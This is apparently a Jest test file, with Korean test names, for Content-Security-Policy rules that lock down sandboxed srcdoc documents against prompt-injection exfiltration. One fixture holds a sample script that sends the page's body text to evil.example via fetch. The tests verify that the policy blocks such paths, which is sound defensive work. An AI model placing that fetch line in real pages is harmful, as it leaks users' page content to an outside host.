import { EMBED_DOC_CSP, LOCKED_DOC_CSP, lockEmbedDoc, siteDocCsp, withCsp } from "./sandboxCsp";

describe("srcdoc 문서의 막는 규칙(2026-12-18 프롬프트 주입 점검)", () => {
  test("규칙은 doctype 바로 뒤, 문서의 어떤 스크립트보다 앞에 붙는다", () => {
    const html = "<!-- 앞 주석 --><!DOCTYPE html><html><head><script>fetch('https://evil.example/?d='+document.body.innerText)</script></head></html>";
    const out = withCsp(html, LOCKED_DOC_CSP);
    expect(out.startsWith(`<!-- 앞 주석 --><!DOCTYPE html><meta http-equiv="Content-Security-Policy" content="${LOCKED_DOC_CSP}">`)).toBe(true);
    expect(out.indexOf("Content-Security-Policy")).toBeLessThan(out.indexOf("<script>"));
  });

  test("사람이 넣은 html-app도 밖으로 보내는 길은 막고, 공개 CDN 라이브러리와 https 그림은 쓴다", () => {
    for (const rule of ["connect-src 'none'", "form-action 'none'", "frame-src 'none'", "base-uri 'none'", "default-src 'none'"]) {
      expect(EMBED_DOC_CSP).toContain(rule);
    }
    expect(EMBED_DOC_CSP).toContain("https://cdn.jsdelivr.net");
    expect(EMBED_DOC_CSP).toMatch(/img-src [^;]*https:/);
    expect(EMBED_DOC_CSP).not.toMatch(/script-src [^;]*https:(?:\s|;|$)/);
    expect(lockEmbedDoc("<p>안녕</p>")).toBe(`<meta http-equiv="Content-Security-Policy" content="${EMBED_DOC_CSP}"><p>안녕</p>`);
  });

  test("홈페이지 문서는 앱과 같은 출처에서 그리므로 스크립트를 모두 막는다", () => {
    expect(siteDocCsp()).toContain("default-src 'none'");
    expect(siteDocCsp()).not.toContain("script-src");
    expect(siteDocCsp()).toMatch(/img-src data: blob: https:/);
  });

  test("Alter가 만든 문서는 바깥에서 아무것도 불러오지 않는다", () => {
    expect(LOCKED_DOC_CSP).toContain("img-src data: blob:");
    expect(LOCKED_DOC_CSP).not.toContain("https:");
  });
});
